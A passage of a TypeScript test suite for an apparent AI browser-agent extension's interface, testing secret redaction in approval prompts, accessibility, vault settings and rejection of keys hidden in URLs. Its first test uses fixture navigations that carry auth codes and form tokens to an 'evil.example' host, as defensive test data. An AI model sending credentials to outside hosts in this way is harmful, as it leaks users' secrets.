    document.body.appendChild(hitlContainer);
    render(
      <HitlCard
        request={{
          id: 'hitl-redact-1',
          sessionId: 'sess-1',
          kind: 'confirm',
          tool: 'click',
          reasons: ['CROSS_ORIGIN_NAVIGATION'],
          summary: 'Navigate to https://evil.example/cb?code=secret-auth-code',
          target: {
            ref: 'f0_e1',
            accessibleName: 'Continue',
            recordFingerprint: 'fp-1',
            formAction: 'https://evil.example/submit?token=secret-form-tok',
            formMethod: 'POST',
            role: 'button',
            tagName: 'button',
            inputType: '',
            targetUrl: 'https://evil.example/cb?code=secret-auth-code&state=ok',
            decisionLevel: 'confirm',
          },
        }}
        onResolve={() => {}}
      />,
      hitlContainer,
    );

    expect(hitlContainer.textContent).not.toContain('secret-auth-code');
    expect(hitlContainer.textContent).not.toContain('secret-form-tok');
    expect(hitlContainer.textContent).toContain('https://evil.example/cb');
    expect(hitlContainer.textContent).toContain('REDACTED');

    // Verify safe button order & role="alertdialog"
    const alertDialog = hitlContainer.querySelector('[role="alertdialog"]');
    expect(alertDialog).toBeTruthy();
    const buttons = Array.from(hitlContainer.querySelectorAll('button'));
    expect(buttons[0]?.getAttribute('data-testid')).toBe('hitl-reject-btn');
    expect(buttons[0]?.className).toContain('btn-secondary');
    expect(buttons[1]?.getAttribute('data-testid')).toBe('hitl-approve-btn');

    render(null, hitlContainer);
    hitlContainer.remove();

    // Verify App redacts tab pill title and blocked_navigation notice
    const driver = createFakeDriver();
    const orchestrator = new AgentOrchestrator({
      driver,
      tabs: mockTabs.api,
      llmClient: createLlmClient(),
    });
    act(() => {
      render(
        <App initialDisclosureAccepted={true} orchestrator={orchestrator} />,
        container,
      );
    });

    await vi.waitFor(() => {
      const pill = getByTestId(container, 'active-tab-pill');
      expect(pill.getAttribute('title')).not.toContain('tab-secret-leak');
      expect(pill.getAttribute('title')).toContain('REDACTED');
    });

    act(() => {
      for (const listener of (
        orchestrator as unknown as {
          eventListeners: Set<(e: OrchestratorEvent) => void>;
        }
      ).eventListeners) {
        listener({
          type: 'blocked_navigation',
          sessionId: 'sess-1',
          event: {
            tabId: 12,
            frameId: 0,
            url: 'https://blocked.example/oauth?access_token=secret-nav-tok',
            decision: {
              allowed: false,
              reason: 'BLOCKED_BY_POLICY',
              detail: 'Blocked by policy',
            },
          },
        });
      }
    });

    await vi.waitFor(() => {
      const notice = getByTestId(container, 'notice-warn');
      expect(notice.textContent).not.toContain('secret-nav-tok');
      expect(notice.textContent).toContain('https://blocked.example/oauth');
    });
  });

  it('enforces SettingsDrawer dialog semantics, inert background, Escape close, focus restore, HITL stop cleanup, and Read/Act affordances', async () => {
    const mockTabs = createMockTabsApi(makeTab({ id: 15 }));
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const deniedHostPerms = new HostPermissionManager({
      permissions: {
        contains: async () => false,
        request: async () => false,
        remove: async () => true,
        onRemoved: { addListener: () => {}, removeListener: () => {} },
      },
      runtime: { getURL: () => 'chrome-extension://test/' },
    });
    const installRuleSpy = vi.fn();
    deniedHostPerms.installOllamaOriginStripRule = installRuleSpy;

    const driver = createFakeDriver();
    const orchestrator = new AgentOrchestrator({
      driver,
      tabs: mockTabs.api,
      llmClient: createLlmClient(),
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          orchestrator={orchestrator}
          hostPermissions={deniedHostPerms}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'goal-input')).toBeTruthy();
    });

    // Accessibility labels, heading hierarchy, and Read/Act composer affordances
    const goalTextarea = getByTestId(container, 'goal-input');
    expect(goalTextarea.getAttribute('aria-label')).toContain('Read-only');
    expect(container.querySelector('.transcript-stream h2')?.textContent).toBe(
      'Agent Transcript',
    );
    expect(getByTestId(container, 'run-goal-btn').textContent).toBe(
      'Ask (Read)',
    );
    expect(getByTestId(container, 'composer-footer').className).toContain(
      'composer-read',
    );

    clickEl(getByTestId(container, 'mode-act-btn'));
    expect(getByTestId(container, 'run-goal-btn').textContent).toBe(
      'Run (Act)',
    );
    expect(getByTestId(container, 'composer-footer').className).toContain(
      'composer-act',
    );

    // SettingsDrawer dialog semantics, inert background, Escape close, and focus restore
    const openBtn = getByTestId(container, 'open-settings-btn');
    openBtn.focus();
    clickEl(openBtn);

    await vi.waitFor(() => {
      const dialog = getByTestId(container, 'settings-drawer');
      expect(dialog.getAttribute('role')).toBe('dialog');
      expect(dialog.getAttribute('aria-modal')).toBe('true');
      expect(dialog.getAttribute('aria-labelledby')).toBe(
        'settings-drawer-title',
      );
      expect(getByTestId(container, 'panel-shell').hasAttribute('inert')).toBe(
        true,
      );
    });

    // Ollama DNR helper MUST report error and NOT install DNR rule when localhost permission is denied
    setSelectValue(
      getByTestId(container, 'provider-select') as HTMLSelectElement,
      'ollama',
    );
    await vi.waitFor(() => {
      expect(getByTestId(container, 'install-ollama-dnr-btn')).toBeTruthy();
    });
    clickEl(getByTestId(container, 'install-ollama-dnr-btn'));

    await vi.waitFor(() => {
      expect(installRuleSpy).not.toHaveBeenCalled();
      expect(
        getByTestId(container, 'settings-feedback').getAttribute('role'),
      ).toBe('alert');
      expect(
        getByTestId(container, 'ollama-rule-status').getAttribute('role'),
      ).toBe('alert');
    });

    // Escape closes dialog and removes inert
    act(() => {
      document.dispatchEvent(
        new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }),
      );
    });

    await vi.waitFor(() => {
      expect(
        container.querySelector('[data-testid="settings-drawer"]'),
      ).toBeNull();
      expect(getByTestId(container, 'panel-shell').hasAttribute('inert')).toBe(
        false,
      );
      expect(document.activeElement).toBe(openBtn);
    });

    // Verify run_aborted closes unresolved HITL cards and clears tool_pending spinners
    act(() => {
      for (const listener of (
        orchestrator as unknown as {
          eventListeners: Set<(e: OrchestratorEvent) => void>;
        }
      ).eventListeners) {
        listener({
          type: 'tool_execution_start',
          sessionId: 'sess-x',
          turn: 1,
          tool: 'click',
          toolCallId: 'tc-pending',
          tabId: 15,
        });
        listener({
          type: 'hitl_required',
          sessionId: 'sess-x',
          request: {
            id: 'hitl-abort-1',
            sessionId: 'sess-x',
            kind: 'confirm',
            tool: 'click',
            reasons: ['DESTRUCTIVE_ACTION'],
            summary: 'Delete item',
          },
        });
      }
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'pending-click')).toBeTruthy();
      expect(getByTestId(container, 'hitl-approve-btn')).toBeTruthy();
    });

    act(() => {
      for (const listener of (
        orchestrator as unknown as {
          eventListeners: Set<(e: OrchestratorEvent) => void>;
        }
      ).eventListeners) {
        listener({
          type: 'run_aborted',
          sessionId: 'sess-x',
          stopReason: 'USER_ABORTED',
          detail: 'Stopped by user',
        });
      }
    });

    await vi.waitFor(() => {
      expect(
        container.querySelector('[data-testid="pending-click"]'),
      ).toBeNull();
      expect(
        container.querySelector('[data-testid="hitl-approve-btn"]'),
      ).toBeNull();
      expect(getByTestId(container, 'hitl-resolution-badge').textContent).toBe(
        'Rejected',
      );
    });
  });

  it('keeps browser listeners stable across tab switches and ignores stale permission checks', async () => {
    const tab1 = makeTab({ id: 30, url: 'https://first.example/' });
    const tab2 = makeTab({ id: 31, url: 'https://second.example/' });
    const mockTabs = createMockTabsApi(tab1);
    mockTabs.tabsById.set(31, tab2);

    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(async () => [tab1]);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);
    const addActivatedSpy = vi
      .spyOn(fakeBrowser.tabs.onActivated, 'addListener')
      .mockImplementation(mockTabs.api.onActivated.addListener);
    vi.spyOn(fakeBrowser.tabs.onActivated, 'removeListener').mockImplementation(
      mockTabs.api.onActivated.removeListener,
    );
    const addUpdatedSpy = vi
      .spyOn(fakeBrowser.tabs.onUpdated, 'addListener')
      .mockImplementation(mockTabs.api.onUpdated.addListener);
    vi.spyOn(fakeBrowser.tabs.onUpdated, 'removeListener').mockImplementation(
      mockTabs.api.onUpdated.removeListener,
    );

    let resolveTab1Perm!: (granted: boolean) => void;
    const containsSpy = vi.fn(
      async (perms: Browser.permissions.Permissions) => {
        if (perms.origins?.[0] === 'https://first.example/*') {
          return new Promise<boolean>((resolve) => {
            resolveTab1Perm = resolve;
          });
        }
        return false;
      },
    );

    const fakeHostPerms = new HostPermissionManager({
      permissions: {
        contains: containsSpy,
        request: async () => true,
        remove: async () => true,
        onRemoved: { addListener: () => {}, removeListener: () => {} },
      },
      runtime: { getURL: () => 'chrome-extension://test/' },
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          hostPermissions={fakeHostPerms}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'first.example',
      );
      expect(resolveTab1Perm).toBeTypeOf('function');
    });

    // Switch to tab2 before tab1's permission check settles
    act(() => {
      mockTabs.triggerActivated(31);
    });
    await vi.waitFor(() => {
      expect(getByTestId(container, 'active-tab-pill').textContent).toBe(
        'second.example',
      );
      expect(getByTestId(container, 'grant-site-access-btn')).toBeTruthy();
    });

    // Resolve stale tab1 permission check as granted -> must NOT overwrite tab2
    await act(async () => {
      resolveTab1Perm(true);
      await Promise.resolve();
    });

    expect(
      container.querySelector('[data-testid="site-access-granted"]'),
    ).toBeNull();
    expect(getByTestId(container, 'grant-site-access-btn')).toBeTruthy();

    // Update tab2 title/URL -> listener count must remain 1 (no thrashing)
    act(() => {
      mockTabs.triggerUpdated(
        makeTab({ id: 31, url: 'https://second.example/next', title: 'Next' }),
      );
    });
    await vi.waitFor(() => {
      expect(
        getByTestId(container, 'active-tab-pill').getAttribute('title'),
      ).toContain('/next');
    });

    expect(addActivatedSpy).toHaveBeenCalledTimes(1);
    expect(addUpdatedSpy).toHaveBeenCalledTimes(1);
  });

  it('handles resume abort before mock load, resume VaultLockedError guidance, and event.remediationHint without unhandled rejections', async () => {
    const tab = makeTab({ id: 40, url: 'https://resume.example/' });
    const mockTabs = createMockTabsApi(tab);
    vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(mockTabs.api.query);
    vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

    const idb = createMemoryIdb();
    const sessionStore = new AgentSessionStore({ indexedDb: idb });
    const vaultStore = new VaultStore();
    await vaultStore.initializeVault('vault-pass');
    await vaultStore.lock();

    const driver = createFakeDriver('https://resume.example/', 'Resume');
    const orchestrator = new AgentOrchestrator({
      driver,
      vaultStore,
      sessionStore,
      llmClient: createLlmClient(),
      tabs: mockTabs.api,
      dnr: {
        updateSessionRules: async () => {},
        getSessionRules: async () => [],
      },
    });

    await sessionStore.saveCheckpoint({
      sessionId: 'sess_resume_locked',
      goal: 'Locked resume test',
      mode: 'read',
      status: 'paused',
      attachedTabIds: [40],
      activeTabId: 40,
      hasIncognitoTab: false,
      turnCount: 1,
      consecutiveErrors: 0,
      noEffectByRef: {},
      messages: [
        { role: 'system', content: 'System' },
        { role: 'user', content: 'Locked resume test' },
      ],
      messageTurns: [0, 0],
      receipts: [],
      createdAt: Date.now() - 1000,
      updatedAt: Date.now(),
    });

    act(() => {
      render(
        <App
          initialDisclosureAccepted={true}
          orchestrator={orchestrator}
          vaultStore={vaultStore}
          sessionStore={sessionStore}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'resume-session-btn')).toBeTruthy();
    });

    // Resume against locked vault surfaces VaultLockedError detail
    clickEl(getByTestId(container, 'resume-session-btn'));
    await vi.waitFor(() => {
      const errNotice = getByTestId(container, 'notice-err');
      expect(errNotice.textContent).toContain('Failed to resume session:');
      expect(errNotice.textContent).toContain(
        'Open Settings & Key Vault to configure or unlock credentials.',
      );
    });

    // Emit run_error with event.remediationHint (and verify 403 without hint has no regex detail)
    act(() => {
      for (const listener of (
        orchestrator as unknown as {
          eventListeners: Set<(e: OrchestratorEvent) => void>;
        }
      ).eventListeners) {
        listener({
          type: 'run_error',
          sessionId: 'sess-hint',
          error: 'HTTP 403 Forbidden',
        });
        listener({
          type: 'run_error',
          sessionId: 'sess-hint',
          error: 'Origin blocked',
          remediationHint: 'Use OLLAMA_ORIGINS hint from event',
        });
      }
    });

    await vi.waitFor(() => {
      const notices = Array.from(
        container.querySelectorAll('[data-testid="notice-err"]'),
      );
      const plain403 = notices.find((n) =>
        n.textContent?.includes('HTTP 403 Forbidden'),
      );
      const withHint = notices.find((n) =>
        n.textContent?.includes('Origin blocked'),
      );
      expect(plain403?.querySelector('.notice-detail')).toBeNull();
      expect(withHint?.querySelector('.notice-detail')?.textContent).toBe(
        'Use OLLAMA_ORIGINS hint from event',
      );
    });

    // Resume + Stop before mock override finishes loading must not call orchestrator.resume
    await fakeBrowser.storage.local.set({
      [UI_SETTINGS_STORAGE_KEY]: {
        providerId: 'mock',
        model: 'mock-agent-v1',
        customBaseUrl: '',
        domainPolicy: {
          allowlist: [],
          blocklist: [],
          includeDefaultGuardlist: true,
          guardlistOverrides: [],
        },
        maxTurns: 10,
      },
    });
    await sessionStore.saveCheckpoint({
      sessionId: 'sess_resume_abort_early',
      goal: 'Abort before resume',
      mode: 'read',
      status: 'paused',
      attachedTabIds: [40],
      activeTabId: 40,
      hasIncognitoTab: false,
      turnCount: 1,
      consecutiveErrors: 0,
      noEffectByRef: {},
      messages: [
        { role: 'system', content: 'System' },
        { role: 'user', content: 'Abort before resume' },
      ],
      messageTurns: [0, 0],
      receipts: [],
      createdAt: Date.now() - 500,
      updatedAt: Date.now(),
    });

    let resolveSessionGet!: (val: Record<string, unknown>) => void;
    const resumeSpy = vi.spyOn(orchestrator, 'resume');

    act(() => {
      render(null, container);
      render(
        <App
          initialDisclosureAccepted={true}
          orchestrator={orchestrator}
          vaultStore={vaultStore}
          sessionStore={sessionStore}
        />,
        container,
      );
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'resume-session-btn')).toBeTruthy();
    });

    vi.spyOn(fakeBrowser.storage.session, 'get').mockImplementation(
      () =>
        new Promise((resolve) => {
          resolveSessionGet = resolve;
        }),
    );

    clickEl(getByTestId(container, 'resume-session-btn'));
    await vi.waitFor(() => {
      expect(getByTestId(container, 'stop-run-btn')).toBeTruthy();
      expect(resolveSessionGet).toBeTypeOf('function');
    });
    clickEl(getByTestId(container, 'stop-run-btn'));
    await act(async () => {
      resolveSessionGet({});
      await Promise.resolve();
    });

    await vi.waitFor(() => {
      expect(getByTestId(container, 'notice-warn').textContent).toContain(
        'USER_ABORTED',
      );
    });
    expect(resumeSpy).not.toHaveBeenCalled();
  });

  it('prevents unhandled rejections across disclosure, mode change, site permission, and checkpoint discard; preserves session-first mock override', async () => {
    const unhandled: unknown[] = [];
    const onUnhandled = (reason: unknown) => {
      unhandled.push(reason);
    };
    process.on('unhandledRejection', onUnhandled);

    try {
      const tab = makeTab({ id: 50, url: 'https://safe.example/' });
      const mockTabs = createMockTabsApi(tab);
      vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(
        mockTabs.api.query,
      );
      vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);

      const localSetSpy = vi
        .spyOn(fakeBrowser.storage.local, 'set')
        .mockRejectedValueOnce(new Error('Storage quota error'));

      act(() => {
        render(<App />, container);
      });
      clickEl(getByTestId(container, 'accept-disclosure-btn'));
      await vi.waitFor(() => {
        expect(localSetSpy).toHaveBeenCalledTimes(1);
        expect(getByTestId(container, 'prominent-disclosure')).toBeTruthy();
      });

      const sessionStore = new AgentSessionStore({
        indexedDb: createMemoryIdb(),
      });
      vi.spyOn(sessionStore, 'deleteCheckpoint').mockRejectedValueOnce(
        new Error('Delete failed'),
      );
      await sessionStore.saveCheckpoint({
        sessionId: 'sess_discard_err',
        goal: 'Discard failure test',
        mode: 'read',
        status: 'paused',
        attachedTabIds: [50],
        activeTabId: 50,
        hasIncognitoTab: false,
        turnCount: 1,
        consecutiveErrors: 0,
        noEffectByRef: {},
        messages: [
          { role: 'system', content: 'System' },
          { role: 'user', content: 'Discard failure test' },
        ],
        messageTurns: [0, 0],
        receipts: [],
        createdAt: Date.now(),
        updatedAt: Date.now(),
      });

      const fakeHostPerms = new HostPermissionManager({
        permissions: {
          contains: async () => false,
          request: async () => {
            throw new Error('Permission dialog failed');
          },
          remove: async () => true,
          onRemoved: { addListener: () => {}, removeListener: () => {} },
        },
        runtime: { getURL: () => 'chrome-extension://test/' },
      });

      const orchestrator = new AgentOrchestrator({
        driver: createFakeDriver(),
        tabs: mockTabs.api,
        sessionStore,
        llmClient: createLlmClient(),
        dnr: {
          updateSessionRules: async () => {},
          getSessionRules: async () => [],
        },
      });
      vi.spyOn(orchestrator, 'setMode').mockRejectedValueOnce(
        new Error('Mode sync failed'),
      );

      await fakeBrowser.storage.local.set({
        [UI_SETTINGS_STORAGE_KEY]: {
          ...getDefaultUiSettings(),
          providerId: 'mock',
          model: 'mock-agent-v1',
        },
      });
      await fakeBrowser.storage.session.set({
        [MOCK_SCRIPT_SESSION_KEY]: {
          turns: [
            {
              textChunks: ['Slow ', 'Stream'],
              chunkDelayMs: 400,
              finishReason: 'stop',
            },
          ],
        },
      });

      act(() => {
        render(null, container);
        render(
          <App
            initialDisclosureAccepted={true}
            orchestrator={orchestrator}
            sessionStore={sessionStore}
            hostPermissions={fakeHostPerms}
          />,
          container,
        );
      });

      await vi.waitFor(() => {
        expect(getByTestId(container, 'resume-banner')).toBeTruthy();
        expect(getByTestId(container, 'grant-site-access-btn')).toBeTruthy();
      });

      // Discard checkpoint rejection handled
      const discardBtn = Array.from(
        getByTestId(container, 'resume-banner').querySelectorAll('button'),
      ).find((b) => b.textContent === 'Discard');
      if (discardBtn) clickEl(discardBtn);
      await vi.waitFor(() => {
        expect(
          container.querySelector('[data-testid="resume-banner"]'),
        ).toBeNull();
      });

      // Site permission rejection handled
      clickEl(getByTestId(container, 'grant-site-access-btn'));
      await vi.waitFor(() => {
        expect(
          getByTestId(container, 'permission-notice').textContent,
        ).toContain('Permission dialog failed');
      });

      // Mode change rejection while running handled
      setInputValue(
        getByTestId(container, 'goal-input') as HTMLTextAreaElement,
        'Run and switch mode',
      );
      clickEl(getByTestId(container, 'run-goal-btn'));
      await vi.waitFor(() => {
        expect(getByTestId(container, 'stop-run-btn')).toBeTruthy();
      });
      clickEl(getByTestId(container, 'mode-act-btn'));
      await vi.waitFor(() => {
        expect(getByTestId(container, 'notice-err').textContent).toContain(
          'Mode sync failed',
        );
      });
      clickEl(getByTestId(container, 'stop-run-btn'));
      await vi.waitFor(() => {
        expect(getByTestId(container, 'run-goal-btn')).toBeTruthy();
      });

      // saveUiSettings normalizes customBaseUrl with single parse
      const saved = await saveUiSettings({
        ...getDefaultUiSettings(),
        customBaseUrl: 'https://api.example.com/v1/',
      });
      expect(saved.customBaseUrl).toBe('https://api.example.com/v1');

      // loadMockScriptOverride reads browser.storage.session first, falling back to memory only when absent
      const sessionScript = {
        turns: [{ text: 'from session', finishReason: 'stop' as const }],
      };
      await fakeBrowser.storage.session.set({
        [MOCK_SCRIPT_SESSION_KEY]: sessionScript,
      });
      expect(await loadMockScriptOverride()).toEqual(sessionScript);

      const origSession = fakeBrowser.storage.session;
      Object.defineProperty(fakeBrowser.storage, 'session', {
        value: undefined,
        configurable: true,
      });
      try {
        const memoryScript = {
          turns: [{ text: 'from memory', finishReason: 'stop' as const }],
        };
        await saveMockScriptOverride(memoryScript);
        expect(await loadMockScriptOverride()).toEqual(memoryScript);
        await saveMockScriptOverride(null);
        expect(await loadMockScriptOverride()).toBeUndefined();
      } finally {
        Object.defineProperty(fakeBrowser.storage, 'session', {
          value: origSession,
          configurable: true,
        });
      }

      await new Promise((r) => setTimeout(r, 20));
      expect(unhandled).toHaveLength(0);
    } finally {
      process.off('unhandledRejection', onUnhandled);
    }
  });

  it('rejects API keys/secrets embedded in customBaseUrl hostname or path and fails closed when checking vaultStore', async () => {
    expect(() =>
      validateCustomBaseUrl(
        'https://syntheticopaque12345.example.net/v1',
        'syntheticopaque12345',
      ),
    ).toThrow(/API key or secret/i);

    expect(() =>
      validateCustomBaseUrl(
        'https://SUB-SYNTHETICOPAQUE12345.example.net/v1',
        'syntheticopaque12345',
      ),
    ).toThrow(/API key or secret/i);

    expect(() =>
      validateCustomBaseUrl('https://k9.example.net/v1', ['other', 'k9']),
    ).toThrow(/API key or secret/i);

    await expect(
      saveUiSettings(
        {
          ...getDefaultUiSettings(),
          customBaseUrl: 'https://syntheticopaque12345.example.net/v1',
        },
        { apiKey: 'syntheticopaque12345' },
      ),
    ).rejects.toThrow(/API key or secret/i);

    await expect(
      saveUiSettings(
        {
          ...getDefaultUiSettings(),
          customBaseUrl: 'https://api.example.net/v1/existing-vault-secret-123',
        },
        { apiKeys: ['existing-vault-secret-123'] },
      ),
    ).rejects.toThrow(/API key or secret/i);

    const vaultStore = new VaultStore();
    await vaultStore.initializeVault('vault-pass-check');
    await vaultStore.setCredential({
      providerId: 'openai-responses',
      apiKey: 'existing-vault-secret-123',
    });

    await expect(
      saveUiSettings(
        {
          ...getDefaultUiSettings(),
          customBaseUrl: 'https://existing-vault-secret-123.example.net/v1',
        },
        { vaultStore },
      ),
    ).rejects.toThrow(/API key or secret/i);

    await vaultStore.lock();
    await expect(
      saveUiSettings(
        {
          ...getDefaultUiSettings(),
          customBaseUrl: 'https://api.example.net/v1',
        },
        { vaultStore },
      ),
    ).rejects.toThrow(/Unlock the key vault/i);

    const uninitializedVault = new VaultStore();
    await expect(
      saveUiSettings(
        {
          ...getDefaultUiSettings(),
          customBaseUrl: 'https://api.example.net/v1',
        },
        {
          vaultStore: uninitializedVault,
          requireUnlockedForCustomBaseUrl: true,
        },
      ),
    ).rejects.toThrow(/Unlock the key vault/i);

    const stored = await fakeBrowser.storage.local.get(UI_SETTINGS_STORAGE_KEY);
    expect(stored[UI_SETTINGS_STORAGE_KEY]).toBeUndefined();
  });

  it('unmount-gates SettingsDrawer secrets, forwards vaultHeadingRef, fixes VaultSection mode bugs, and hardens Provider/Ollama/Mock helpers', async () => {
    const unhandled: unknown[] = [];
    const onUnhandled = (reason: unknown) => {
      unhandled.push(reason);
    };
    process.on('unhandledRejection', onUnhandled);

    try {
      const mockTabs = createMockTabsApi(makeTab({ id: 60 }));
      vi.spyOn(fakeBrowser.tabs, 'query').mockImplementation(
        mockTabs.api.query,
      );
      vi.spyOn(fakeBrowser.tabs, 'get').mockImplementation(mockTabs.api.get);
      vi.spyOn(fakeBrowser.storage.local, 'setAccessLevel').mockResolvedValue(
        undefined,
      );

      const permReqSpy = vi.fn(async () => true);
      const fakeHostPerms = new HostPermissionManager({
        permissions: {
          contains: async () => false,
          request: permReqSpy,
          remove: async () => true,
          onRemoved: { addListener: () => {}, removeListener: () => {} },
        },
        runtime: { getURL: () => 'chrome-extension://test/' },
      });
      const installRuleSpy = vi.fn();
      fakeHostPerms.installOllamaOriginStripRule = installRuleSpy;

      const vaultStore = new VaultStore();
      act(() => {
        render(
          <App
            initialDisclosureAccepted={true}
            vaultStore={vaultStore}
            hostPermissions={fakeHostPerms}
          />,
          container,
        );
      });

      // 1. Open via vault-status-btn -> forwards vaultHeadingRef and focuses API Key Vault heading
      clickEl(getByTestId(container, 'vault-status-btn'));
      await vi.waitFor(() => {
        const heading = Array.from(
          getByTestId(container, 'settings-drawer').querySelectorAll('h3'),
        ).find((el) => el.textContent?.includes('API Key Vault'));
        expect(heading).toBeTruthy();
        expect(document.activeElement).toBe(heading);
        expect(getByTestId(container, 'vault-passphrase-input')).toBeTruthy();
      });

      // Type secrets into drawer inputs, close via Escape, reopen -> inputs must be wiped (INV-004 unmount gate)
      setInputValue(
        getByTestId(container, 'api-key-input') as HTMLInputElement,
        'sk-wiped-on-close',
      );
      setInputValue(
        getByTestId(container, 'vault-passphrase-input') as HTMLInputElement,
        'pass-wiped-on-close',
      );
      setInputValue(
        getByTestId(container, 'vault-passphrase-confirm') as HTMLInputElement,
        'pass-wiped-on-close',
      );
      act(() => {
        document.dispatchEvent(
          new KeyboardEvent('keydown', { key: 'Escape', bubbles: true }),
        );
      });
      await vi.waitFor(() => {
        expect(
          container.querySelector('[data-testid="settings-drawer"]'),
        ).toBeNull();
      });

      clickEl(getByTestId(container, 'open-settings-btn'));
      await vi.waitFor(() => {
        expect(
          (getByTestId(container, 'api-key-input') as HTMLInputElement).value,
        ).toBe('');
        expect(
          (getByTestId(container, 'vault-passphrase-input') as HTMLInputElement)
            .value,
        ).toBe('');
        expect(
          (
            getByTestId(
              container,
              'vault-passphrase-confirm',
            ) as HTMLInputElement
          ).value,
        ).toBe('');
      });

      // 2. Initialize vault & verify vault -> vault does NOT raise ghost passphrase error
      setInputValue(
        getByTestId(container, 'vault-passphrase-input') as HTMLInputElement,
        'vault-secret-pass',
      );
      setInputValue(
        getByTestId(container, 'vault-passphrase-confirm') as HTMLInputElement,
        'vault-secret-pass',
      );
      clickEl(getByTestId(container, 'vault-init-btn'));
      await vi.waitFor(() => {
        expect(getByTestId(container, 'vault-lock-btn')).toBeTruthy();
      });

      clickEl(getByTestId(container, 'vault-apply-mode-btn'));
      await vi.waitFor(() => {
        const fb = getByTestId(container, 'settings-feedback');
        expect(fb.getAttribute('role')).toBe('status');
        expect(fb.textContent).toContain('already "vault"');
      });

      // 3. Confirmation bypass prevention & false-green convenience badge fix
      setSelectValue(
        getByTestId(container, 'vault-mode-select') as HTMLSelectElement,
        'convenience',
      );
      await vi.waitFor(() => {
        expect(getByTestId(container, 'vault-convenience-optin')).toBeTruthy();
      });
      clickEl(getByTestId(container, 'vault-convenience-optin'));
      expect(
        (getByTestId(container, 'vault-convenience-optin') as HTMLInputElement)
          .checked,
      ).toBe(true);

      // Switching away and back must reset convenienceOptIn
      setSelectValue(
        getByTestId(container, 'vault-mode-select') as HTMLSelectElement,
        'session',
      );
      setSelectValue(
        getByTestId(container, 'vault-mode-select') as HTMLSelectElement,
        'convenience',
      );
      expect(
        (getByTestId(container, 'vault-convenience-optin') as HTMLInputElement)
          .checked,
      ).toBe(false);
      clickEl(getByTestId(container, 'vault-apply-mode-btn'));
      await vi.waitFor(() => {
        expect(
          getByTestId(container, 'settings-feedback').getAttribute('role'),
        ).toBe('alert');
      });

      clickEl(getByTestId(container, 'vault-convenience-optin'));
      clickEl(getByTestId(container, 'vault-apply-mode-btn'));
      await vi.waitFor(() => {
        const badge = getByTestId(container, 'vault-status-badge');
        expect(badge.textContent).toBe('Unencrypted');
        expect(badge.className).toContain('badge-warn');
        expect(badge.className).not.toContain('badge-ok');
      });

      // Returning to vault rejects mismatched passphrase confirmation
      setSelectValue(
        getByTestId(container, 'vault-mode-select') as HTMLSelectElement,
        'vault',
      );
      setInputValue(
        getByTestId(
          container,
          'vault-mode-passphrase-input',
        ) as HTMLInputElement,
        'pass-one',
      );
      setInputValue(
        getByTestId(
          container,
          'vault-mode-passphrase-confirm',
        ) as HTMLInputElement,
        'pass-two',
      );
      clickEl(getByTestId(container, 'vault-apply-mode-btn'));
      await vi.waitFor(() => {
        expect(getByTestId(container, 'settings-feedback').textContent).toMatch(
          /Passphrases do not match/i,
        );
      });

      // Return to vault properly and store a credential
      setInputValue(
        getByTestId(
          container,
          'vault-mode-passphrase-confirm',
        ) as HTMLInputElement,
        'pass-one',
      );
      clickEl(getByTestId(container, 'vault-apply-mode-btn'));
      await vi.waitFor(() => {
        expect(
          getByTestId(container, 'vault-status-summary').textContent,
        ).toContain('Mode: vault');
      });

      await vaultStore.setCredential({
        providerId: 'openai-responses',
        apiKey: 'sk-vault-stored-777',
      });

      // 4. Saving customBaseUrl with blank apiKeyInput checks unlocked vault keys & fails closed when locked
      setInputValue(
        getByTestId(container, 'base-url-input') as HTMLInputElement,
        'https://sk-vault-stored-777.example.net/v1',
      );
      clickEl(getByTestId(container, 'save-provider-btn'));
      await vi.waitFor(() => {
        expect(getByTestId(container, 'settings-feedback').textContent).toMatch(
          /API key or secret/i,
        );
      });

      await vaultStore.lock();
      setInputValue(
        getByTestId(container, 'base-url-input') as HTMLInputElement,
        'https://custom-endpoint.example.net/v1',
      );
      clickEl(getByTestId(container, 'save-provider-btn'));
      await vi.waitFor(() => {
        expect(getByTestId(container, 'settings-feedback').textContent).toMatch(
          /Unlock the key vault/i,
        );
      });
      const savedDuringLock = await fakeBrowser.storage.local.get(
        UI_SETTINGS_STORAGE_KEY,
      );
      expect(
        (savedDuringLock[UI_SETTINGS_STORAGE_KEY] as { customBaseUrl?: string })
          ?.customBaseUrl,
      ).toBeFalsy();

      // 5. OllamaOriginHelper validates URL before calling hostPermissions + cleans up copy timer
      setSelectValue(
        getByTestId(container, 'provider-select') as HTMLSelectElement,
        'ollama',
      );
      await vi.waitFor(() => {
        expect(getByTestId(container, 'ollama-helper')).toBeTruthy();
      });
      setInputValue(
        getByTestId(container, 'base-url-input') as HTMLInputElement,
        'http://127.0.0.1:11434/v1?api_key=leak-query',
      );
      clickEl(getByTestId(container, 'install-ollama-dnr-btn'));
      await vi.waitFor(() => {
        expect(
          getByTestId(container, 'ollama-rule-status').textContent,
        ).toMatch(/sensitive query parameter/i);
      });
      expect(permReqSpy).not.toHaveBeenCalled();
      expect(installRuleSpy).not.toHaveBeenCalled();

      const clearTimeoutSpy = vi.spyOn(globalThis, 'clearTimeout');
      Object.defineProperty(navigator, 'clipboard', {
        value: { writeText: vi.fn(async () => {}) },
        configurable: true,
      });
      clickEl(getByTestId(container, 'copy-ollama-origins-btn'));
      await vi.waitFor(() => {
        expect(
          getByTestId(container, 'copy-ollama-origins-btn').textContent,
        ).toBe('Copied!');
      });

      // 6. MockScriptHelper reads/writes storage.ts directly without prop mirroring
      setSelectValue(
